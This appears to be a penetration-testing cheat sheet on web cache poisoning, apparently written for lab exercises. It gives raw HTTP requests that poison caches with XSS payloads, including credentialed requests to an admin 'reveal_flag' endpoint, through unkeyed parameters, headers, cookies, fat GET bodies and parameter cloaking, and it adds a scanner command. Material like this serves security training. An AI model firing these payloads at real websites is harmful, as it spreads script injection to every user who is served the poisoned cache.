# Web Cache Poisoning

Used to distribute another vulnerability in the web application to a large number of users.

## Identify Unkeyed Parametes

Headers to look for:

```
X-Cache-Status
```

Response header values:

- HIT = Response Cached
- MISS = Response NOT Cached

### 1) Test for unkeyed GET parameters

Example:

```
GET /index.php?language=en HTTP/1.1
Host: domain.local
```

Then send a similar response with a different parameter values

```
GET /index.php?language=it HTTP/1.1
Host: domain.local
```

**If you send the exact same response twice, it will be cached the second time.**

If no sanitization is occurred, inject malicious payload to be cached, then served on any victim that browses the page

```
GET /index.php?language=unusedvalue&ref="><script>alert(1)</script> HTTP/1.1
Host: domain.local
```

Another XSS Payload we can use is:

```
<script>var xhr=new XMLHttpRequest();xhr.open('GET','/admin.php?reveal_flag=1',true);xhr.withCredentials=true;xhr.send();</script>
```

It can also apply to HTTP Headers as well

```
GET /index.php?language=de HTTP/1.1
Host: domain.local
X-Backend-Server: testserver.htb"></script><script>var xhr=new XMLHttpRequest();xhr.open('GET','/admin.php?reveal_flag=1',true);xhr.withCredentials=true;xhr.send();//
```

### 2) Test for unkeyed Cookies

Example: If cookie value is unkeyed, send this payload example:

```
GET /index.php HTTP/1.1
Host: domain.local
Cookie: consent=1;
```

With this payload, if this is cached, any user that visits the website is served the content as if they already consented.

### 3) Web Cache bypass

Append these headers to your request to ensure that the web cache will respect them and it will reach the web server. The current cache needs to expire for it to work. You can look for the Cache-Control header in the response to check how many senods the responds remains fresh.

```
Cache-Control: no-cache
```
```
Pragma: no-cache
```

### 4) Cache Busters

A cache buster is a unique parameter value that only we use to guarantee a unique cache key. Since we have a unique cache key, only we get served the poisoned response and no real users are affected.

Example:

```
GET /index.php?language=unusedvalue&ref="><script>alert(1)</script> HTTP/1.1
Host: domain.local
```

Since the value we sent in the language parameter is a unique value that no real user would ever set, it is our cache buster.

### 5) Fat GET 

Fat GET requests are HTTP GET requests that contain a request body.

In short, a web server might be misconfigured to process GET parameters on the request body.

```
GET /index.php?language=en HTTP/1.1
Host: domain.local
Content-Length: 11

language=de
```

In our example, if the response contains German text, then our attack was successful.

Now do with XSS vulnerability for example:

```
GET /index.php?language=de HTTP/1.1
Host: domain.local
Content-Length: 142

ref="><script>var xhr = new XMLHttpRequest();xhr.open('GET', '/admin.php?reveal_flag=1', true);xhr.withCredentials = true;xhr.send();</script>
```

If we detect our payload in the response, the attack was successful.

### 6) Parameter Cloaking

Example payload:

```
GET /?language=en&a=b;language=de HTTP/1.1
Host: domain.local
```

If the response displays German text, the attack was successful.

XSS Payload example:

```
GET /?language=de&a=b;ref=%22%3E%3Cscript%3Evar%20xhr%20=%20new%20XMLHttpRequest()%3bxhr.open(%27GET%27,%20%27/admin?reveal_flag=1%27,%20true)%3bxhr.withCredentials%20=%20true%3bxhr.send()%3b%3C/script%3E HTTP/1.1
Host: domain.local
```

## Tools

### WVCS

Link: https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner

### 1) Run a scan against a web application and generate a report

```
wcvs -u https://domain.local/ -sp language=en -gr
```

